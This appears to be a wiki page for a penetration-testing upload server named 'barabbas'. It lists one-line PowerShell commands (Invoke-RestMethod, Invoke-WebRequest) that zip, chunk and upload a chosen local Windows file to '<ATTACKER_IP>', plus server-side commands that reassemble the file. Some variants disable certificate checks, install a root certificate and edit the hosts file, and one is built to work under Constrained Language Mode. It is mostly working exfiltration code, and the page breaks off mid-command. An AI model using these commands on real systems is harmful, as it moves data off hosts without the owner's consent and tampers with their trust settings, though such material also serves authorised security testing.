# Windows CLI clients

This chapter documents CLI client configurations of built-in Windows OS system tools, which can be used to upload files, using HTTP.
This list is by no means comprehensive. Many alternatives exist, on top of the most commonly encountered options, listed here. The same applies to the methods documented here (i.e. the clients, documented here, may be used in different/additional ways, to achieve the same goal).
This list may be updated/expanded.

Tested environments:
  * Windows 10 Pro x64 build 19042 + PowerShell 5.1.19041.906

NOTES:
* all commands require modifying variable values, marked with angle brackets (e.g. ```$TARGET_FILE="<LOCAL_FILE_NAME>"``` ➔ ```$TARGET_FILE="data.csv"```)
  * user-specified variables are defined at the start of each one-line command (up until ```echo '[*] STARTING FILE UPLOAD'```; modify these)
* in order to transfer more than one file at once, copy all target files into a writable directory and compress it (e.g. using built-in ZIP/PowerShell ZIP or [7z](https://7-zip.org)), into one file and upload that file
  * alternatively, modify the respective client command, as required
* all client configurations follow the same process
  * HTTP: (if applicable,) create Authentication header, manually ➔ (if applicable,) generate data boundary marker ➔ compress target file using PowerShell ZIP ➔ split ZIP file in chunks ➔ (if applicable,) construct POST body for each ZIP file chunk ➔ upload each ZIP file chunk, using specified client; display server response ➔ calculate MD5 checksum of each ZIP file chunk; delete all temporary files ➔ delete ZIP file; calculate MD5 checksum of target file
  * HTTPS: (if applicable,) create Authentication header, manually ➔ (if applicable,) obtain and process X.509 certificate ➔ (if applicable,) save X.509 certificate, locally; display relevant details ➔ (if applicable,) store certificate on local machine certificate store ➔ (if applicable,) modify ```hosts``` file ➔ (if applicable,) generate data boundary marker ➔ compress target file using PowerShell ZIP ➔ split ZIP file in chunks ➔ (if applicable,) construct POST body for each ZIP file chunk ➔ upload each ZIP file chunk, using specified client; display server response ➔ calculate MD5 checksum of each ZIP file chunk; delete all temporary files ➔ (if applicable,) restore ```hosts``` file ➔ (if applicable,) delete locally saved X.509 certificate ➔ delete ZIP file; calculate MD5 checksum of target file
* all commands, listed here, have been tested and should cover most commonly encountered environments/scenarios
  * additionally adapt (i.e. modify/fine tune), if/where required
    * if (for any reason) it is not possible to use PowerShell ZIP, use another available file archiving tool or upload uncompressed (change value of ```Content-Type```, accordingly)
    * to make compatible with older PowerShell builds, within supported PowerShell versions, some PowerShell cmdlets may require further tuning (not tested)
    * to make compatible with older PowerShell versions/Windows OS-es, if not supported, completely avoid using PowerShell ZIP (not tested)
    * if required, change chunk size
* server may get stuck (i.e. become unresponsive/disfunctional), during consecutive uploads of large files
  * during testing, all such encountered issues were successfully solved, via server and PowerShell session restart
* for the sake of providing a better overview on this page, (only) two sets of screenshots are provided, per client (instead of providing them for each available command; with the exception of CLM versions)
  * one for the most secure client configuration, for scenarios with local administrative privileges available
  * one for the most secure client configuration, for scenarios with no local administrative privileges available
  * since less secure configurations are derived from more secure configurations, those screenshots should suffice (i.e. provide a picture)
* confirmed to be working with the following tools:
  * [Evil-WinRM](https://github.com/Hackplayers/evil-winrm)
  * [netcat](https://eternallybored.org/misc/netcat/)

## Client overview

* ```Invoke-RestMethod```
  * PowerShell cmdlet
    * introduced in v3.0
  * works with CLM (Constrained Language Mode), in specific client configurations (HTTP/cleartext, in a simplified form; documented here)
    * possible, when only [allowed types](https://docs.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_language_modes) are used
  * for X.509 certificate validation to work, its Common Name field must contain one of the following:
    * a locally DNS-resolvable hostname/FQDN
      * solved, by modifying the ```hosts``` file (requires local administrative privileges)
    * the IP address of the listening network interface (that is being accessed; requires local administrative privileges)
      * NOTE: no real advantage is gained, since the client still must be executed with elevated privileges (i.e. only avoids writing to ```hosts``` file)
  * works good/reliable
    * uploading larger files consistently fails, after a certain length (between 10 MB and 100 MB file sizes), as observed during testing
      * workaround - compress target file with PowerShell ZIP and split it into chunks; change to ```Content-Type: application/zip```; upload each chunk separately
    * using ```Credentials``` parameter results with errors, when uploading larger files, as observed during testing
      * workaround - manually add HTTP ```Authorization``` request header
  * slow (compared to ```System.Net.WebClient```)

* ```Invoke-WebRequest```
  * PowerShell cmdlet
    * introduced in v3.0
  * works with CLM (Constrained Language Mode), in specific client configurations (HTTP/cleartext, in a simplified form; documented here)
    * possible, when only [allowed types](https://docs.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_language_modes) are used
  * for X.509 certificate validation to work, its Common Name field must contain one of the following:
    * a locally DNS-resolvable hostname/FQDN
      * solved, by modifying the ```hosts``` file (requires local administrative privileges)
    * the IP address of the listening network interface (that is being accessed; requires local administrative privileges)
      * NOTE: no real advantage is gained, since the client still must be executed with elevated privileges (i.e. only avoids writing to ```hosts``` file)
  * works good/reliable
    * uploading larger files consistently fails, after a certain length (between 10 MB and 100 MB file sizes), as observed during testing
      * workaround - compress target file with PowerShell ZIP and split it into chunks; change to ```Content-Type: application/zip```; upload each chunk separately
    * using ```Credentials``` parameter results with errors, when uploading larger files, as observed during testing
      * workaround - manually add HTTP ```Authorization``` request header
  * slow (compared to ```System.Net.WebClient```)

* ```System.Net.WebClient```
  * .NET framework API class
  * for X.509 certificate validation to work, its Common Name field must contain one of the following:
    * a locally DNS-resolvable hostname/FQDN
      * solved, by modifying the ```hosts``` file (requires local administrative privileges)
    * the IP address of the listening network interface (that is being accessed; requires local administrative privileges)
      * NOTE: no real advantage is gained, since the client still must be executed with elevated privileges (i.e. only avoids writing to ```hosts``` file)
  * works good/reliable
    * uploading larger files consistently fails, after a certain length (between 10 MB and 100 MB file sizes), as observed during testing
      * workaround - compress target file with PowerShell ZIP and split it into chunks; change to ```Content-Type: application/zip```; upload each chunk separately
  * very fast (compared to ```Invoke-RestMethod``` and ```Invoke-WebRequest```)

## ```Invoke-RestMethod```

### HTTPS; authentication - check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas
```
2. [CLIENT] - upload file - run with **local administrative privileges**
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; $USERNAME="<USERNAME>"; $PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; $curr_dir=$pwd; $b64_enc_up=[System.Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes("$USERNAME`:$PASSWORD")); $headers=@{'Authorization'="Basic $b64_enc_up"}; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $webRequest=[Net.WebRequest]::Create("https://$IP`:$PORT/"); try {$webRequest.GetResponse()} catch {}; $cert=$webRequest.ServicePoint.Certificate; $certBytes=$cert.Export([Security.Cryptography.X509Certificates.X509ContentType]::Cert); $oPem=(New-Object System.Text.StringBuilder); $oPem.AppendLine("-----BEGIN CERTIFICATE-----") > $null; $oPem.AppendLine([System.Convert]::ToBase64String($certBytes,1)) > $null; $oPem.AppendLine("-----END CERTIFICATE-----") > $null; $oPem.ToString() | Out-File $curr_dir\cert.pem; echo ''; Write-Host ("SHA256 Fingerprint=" + $([System.BitConverter]::ToString($cert.GetCertHash("SHA256")))); Write-Host ("   Issuer: " + $cert.Issuer); echo "   Validity"; Write-Host ("      Not Before: " + $cert.GetEffectiveDateString()); Write-Host ("      Not After : " + $cert.GetExpirationDateString()); Write-Host ("   Subject: " + $cert.Subject); $hostname=($cert.Issuer.Split(',')[0]).Substring(3); certutil.exe -addstore "Root" "$curr_dir\cert.pem" > $null; $URI="https://$hostname`:$PORT/"; $hostsfile='C:\Windows\System32\drivers\etc\hosts'; Add-Content $hostsfile "`n$IP $hostname"; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $marker=(-join(((48..57)+(97..102))*80 | Get-Random -Count 64 | %{[char]$_})); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); "--$marker`nContent-Disposition: form-data; name=`"file`"; filename=`"CHUNK_$chunk`_$TARGET_FILE.zip`"`nContent-Type: application/zip" | Out-File -FilePath $curr_dir\body_file_prefix; "--$marker--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -raw $curr_dir\body_file_prefix, $outfile, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-RestMethod -Uri $URI -Headers $headers -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=$marker"); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $curr_dir\body_file_prefix, $curr_dir\body_file_postfix, $curr_dir\test_body, $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip, $curr_dir\cert.pem; $hosts=Get-Content $hostsfile; $hosts[0..($hosts.count - 3)] > $hostsfile; Get-ChildItem Cert:\LocalMachine\Root | Where-Object {$_.Subject -match $hostname} | Remove-Item -Force
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_invoke-restmethod_https_authn_check_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_invoke-restmethod_https_authn_check_2.jpg">
</p>

### HTTPS; authentication - no check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas
```
2. [CLIENT] - upload file
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; $USERNAME="<USERNAME>"; $PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; $URI="https://$IP`:$PORT/"; $curr_dir=$pwd; $b64_enc_up=[System.Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes("$USERNAME`:$PASSWORD")); $headers=@{'Authorization'="Basic $b64_enc_up"}; [System.Net.ServicePointManager]::ServerCertificateValidationCallback={$true}; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $marker=(-join(((48..57)+(97..102))*80 | Get-Random -Count 64 | %{[char]$_})); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); "--$marker`nContent-Disposition: form-data; name=`"file`"; filename=`"CHUNK_$chunk`_$TARGET_FILE.zip`"`nContent-Type: application/zip" | Out-File -FilePath $curr_dir\body_file_prefix; "--$marker--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -raw $curr_dir\body_file_prefix, $outfile, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-RestMethod -Uri $URI -Headers $headers -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=$marker"); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $curr_dir\body_file_prefix, $curr_dir\body_file_postfix, $curr_dir\test_body, $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_invoke-restmethod_https_authn_no_check_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_invoke-restmethod_https_authn_no_check_2.jpg">
</p>

### HTTPS; no authentication - check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas -da
```
2. [CLIENT] - upload file - run with **local administrative privileges**
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; $curr_dir=$pwd; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $webRequest=[Net.WebRequest]::Create("https://$IP`:$PORT/"); try {$webRequest.GetResponse()} catch {}; $cert=$webRequest.ServicePoint.Certificate; $certBytes=$cert.Export([Security.Cryptography.X509Certificates.X509ContentType]::Cert); $oPem=(New-Object System.Text.StringBuilder); $oPem.AppendLine("-----BEGIN CERTIFICATE-----") > $null; $oPem.AppendLine([System.Convert]::ToBase64String($certBytes,1)) > $null; $oPem.AppendLine("-----END CERTIFICATE-----") > $null; $oPem.ToString() | Out-File $curr_dir\cert.pem; echo ''; Write-Host ("SHA256 Fingerprint=" + $([System.BitConverter]::ToString($cert.GetCertHash("SHA256")))); Write-Host ("   Issuer: " + $cert.Issuer); echo "   Validity"; Write-Host ("      Not Before: " + $cert.GetEffectiveDateString()); Write-Host ("      Not After : " + $cert.GetExpirationDateString()); Write-Host ("   Subject: " + $cert.Subject); $hostname=($cert.Issuer.Split(',')[0]).Substring(3); certutil.exe -addstore "Root" "$curr_dir\cert.pem" > $null; $URI="https://$hostname`:$PORT/"; $hostsfile='C:\Windows\System32\drivers\etc\hosts'; Add-Content $hostsfile "`n$IP $hostname"; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $marker=(-join(((48..57)+(97..102))*80 | Get-Random -Count 64 | %{[char]$_})); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); "--$marker`nContent-Disposition: form-data; name=`"file`"; filename=`"CHUNK_$chunk`_$TARGET_FILE.zip`"`nContent-Type: application/zip" | Out-File -FilePath $curr_dir\body_file_prefix; "--$marker--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -raw $curr_dir\body_file_prefix, $outfile, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-RestMethod -Uri $URI -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=$marker"); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $curr_dir\body_file_prefix, $curr_dir\body_file_postfix, $curr_dir\test_body, $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip, $curr_dir\cert.pem; $hosts=Get-Content $hostsfile; $hosts[0..($hosts.count - 3)] > $hostsfile; Get-ChildItem Cert:\LocalMachine\Root | Where-Object {$_.Subject -match $hostname} | Remove-Item -Force
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

### HTTPS; no authentication - no check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas -da
```
2. [CLIENT] - upload file
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; $URI="https://$IP`:$PORT/"; $curr_dir=$pwd; [System.Net.ServicePointManager]::ServerCertificateValidationCallback={$true}; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $marker=(-join(((48..57)+(97..102))*80 | Get-Random -Count 64 | %{[char]$_})); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); "--$marker`nContent-Disposition: form-data; name=`"file`"; filename=`"CHUNK_$chunk`_$TARGET_FILE.zip`"`nContent-Type: application/zip" | Out-File -FilePath $curr_dir\body_file_prefix; "--$marker--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -raw $curr_dir\body_file_prefix, $outfile, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-RestMethod -Uri $URI -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=$marker"); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $curr_dir\body_file_prefix, $curr_dir\body_file_postfix, $curr_dir\test_body, $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

### HTTP; authentication

1. [SERVER] - setup web server
```
sudo su
barabbas -de -p <PORT>
```
2. [CLIENT] - upload file
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; $USERNAME="<USERNAME>"; $PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; $URI="http://$IP`:$PORT/"; $curr_dir=$pwd; $b64_enc_up=[System.Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes("$USERNAME`:$PASSWORD")); $headers=@{'Authorization'="Basic $b64_enc_up"}; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $marker=(-join(((48..57)+(97..102))*80 | Get-Random -Count 64 | %{[char]$_})); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); "--$marker`nContent-Disposition: form-data; name=`"file`"; filename=`"CHUNK_$chunk`_$TARGET_FILE.zip`"`nContent-Type: application/zip" | Out-File -FilePath $curr_dir\body_file_prefix; "--$marker--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -raw $curr_dir\body_file_prefix, $outfile, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-RestMethod -Uri $URI -Headers $headers -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=$marker"); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $curr_dir\body_file_prefix, $curr_dir\body_file_postfix, $curr_dir\test_body, $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

### HTTP; no authentication

1. [SERVER] - setup web server
```
sudo su
barabbas -da -de -p <PORT>
```
2. [CLIENT] - upload file
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; $URI="http://$IP`:$PORT/"; $curr_dir=$pwd; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $marker=(-join(((48..57)+(97..102))*80 | Get-Random -Count 64 | %{[char]$_})); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); "--$marker`nContent-Disposition: form-data; name=`"file`"; filename=`"CHUNK_$chunk`_$TARGET_FILE.zip`"`nContent-Type: application/zip" | Out-File -FilePath $curr_dir\body_file_prefix; "--$marker--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -raw $curr_dir\body_file_prefix, $outfile, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-RestMethod -Uri $URI -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=$marker"); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; certutil.exe -hashfile $outfile md5; Remove-Item $curr_dir\body_file_prefix, $curr_dir\body_file_postfix, $curr_dir\test_body, $outfile; $chunk+=1; }; $ifstream.close(); echo ''; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5; Remove-Item -Recurse -Force $curr_dir\temp_zip, $curr_dir\$TARGET_FILE.zip
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; chunk_count=$(ls -1 CHUNK_* | grep "$TARGET_FILE" | wc -l); cat CHUNK_1_"$TARGET_FILE".zip > $TARGET_FILE.zip; for ((index=2; index<=$chunk_count; index++)); do cat CHUNK_$index\_"$TARGET_FILE".zip >> "$TARGET_FILE".zip; done; rm CHUNK_*_"$TARGET_FILE".zip; unzip "$TARGET_FILE".zip; rm "$TARGET_FILE".zip; md5sum "$TARGET_FILE"
```

### HTTP; no authentication - **works with CLM**

1. [SERVER] - setup web server
```
sudo su
barabbas -da -de -p <PORT>
```
2. [CLIENT] - upload file
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; $URI = "http://$IP`:$PORT/"; $curr_dir=$pwd; "--4a39c46b-6e4f-4633-85de-2c384ff84f27`nContent-Disposition: form-data; name=`"file`"; filename=`"$TARGET_FILE`"`nContent-Type: application/octet-stream" | Out-File -FilePath $curr_dir\body_file_prefix; "--4a39c46b-6e4f-4633-85de-2c384ff84f27--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -raw $curr_dir\body_file_prefix, $curr_dir\$TARGET_FILE, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-RestMethod -Uri $URI -Method Post -InFile $curr_dir\test_body -ContentType "multipart/form-data; boundary=4a39c46b-6e4f-4633-85de-2c384ff84f27"); $output -match "</span></strong> (?<result>.*)</pre>" > $nul; echo ''; $matches['result']; Remove-Item $curr_dir\body_file_postfix, $curr_dir\body_file_prefix, $curr_dir\test_body; certutil.exe -hashfile $curr_dir\$TARGET_FILE md5
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_invoke-restmethod_http_no_authn_clm_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_windows_invoke-restmethod_http_no_authn_clm_2.jpg">
</p>

## ```Invoke-WebRequest```

### HTTPS; authentication - check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas
```
2. [CLIENT] - upload file - run with **local administrative privileges**
```
$TARGET_FILE="<LOCAL_FILE_NAME>"; $IP="<ATTACKER_IP>"; $PORT="<PORT>"; $USERNAME="<USERNAME>"; $PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; $curr_dir=$pwd; $b64_enc_up=[System.Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes("$USERNAME`:$PASSWORD")); $headers=@{'Authorization'="Basic $b64_enc_up"}; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $webRequest=[Net.WebRequest]::Create("https://$IP`:$PORT/"); try {$webRequest.GetResponse()} catch {}; $cert=$webRequest.ServicePoint.Certificate; $certBytes=$cert.Export([Security.Cryptography.X509Certificates.X509ContentType]::Cert); $oPem=(New-Object System.Text.StringBuilder); $oPem.AppendLine("-----BEGIN CERTIFICATE-----") > $null; $oPem.AppendLine([System.Convert]::ToBase64String($certBytes,1)) > $null; $oPem.AppendLine("-----END CERTIFICATE-----") > $null; $oPem.ToString() | Out-File $curr_dir\cert.pem; echo ''; Write-Host ("SHA256 Fingerprint=" + $([System.BitConverter]::ToString($cert.GetCertHash("SHA256")))); Write-Host ("   Issuer: " + $cert.Issuer); echo "   Validity"; Write-Host ("      Not Before: " + $cert.GetEffectiveDateString()); Write-Host ("      Not After : " + $cert.GetExpirationDateString()); Write-Host ("   Subject: " + $cert.Subject); $hostname=($cert.Issuer.Split(',')[0]).Substring(3); certutil.exe -addstore "Root" "$curr_dir\cert.pem" > $null; $URI="https://$hostname`:$PORT/"; $hostsfile='C:\Windows\System32\drivers\etc\hosts'; Add-Content $hostsfile "`n$IP $hostname"; mkdir $curr_dir\temp_zip > $null; Copy-Item $TARGET_FILE $curr_dir\temp_zip; Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory("$curr_dir\temp_zip", "$curr_dir\$TARGET_FILE.zip"); $marker=(-join(((48..57)+(97..102))*80 | Get-Random -Count 64 | %{[char]$_})); $ifstream=[System.IO.File]::OpenRead("$curr_dir\$TARGET_FILE.zip"); $chunk=1; $buffer=(New-Object byte[] 10485760); while($ifbytes=$ifstream.Read($buffer, 0, 10485760)) {$outfile="$curr_dir\CHUNK_$chunk`_$TARGET_FILE.zip"; $ofstream=[System.IO.File]::OpenWrite($outfile); $ofstream.Write($buffer, 0, $ifbytes); $ofstream.close(); "--$marker`nContent-Disposition: form-data; name=`"file`"; filename=`"CHUNK_$chunk`_$TARGET_FILE.zip`"`nContent-Type: application/zip" | Out-File -FilePath $curr_dir\body_file_prefix; "--$marker--`n" | Out-File -FilePath $curr_dir\body_file_postfix; Get-Content -raw $curr_dir\body_file_prefix, $outfile, $curr_dir\body_file_postfix | Set-Content $curr_dir\test_body; $output=(Invoke-WebRequest -Uri $URI -Headers $headers -Method Post -InFile 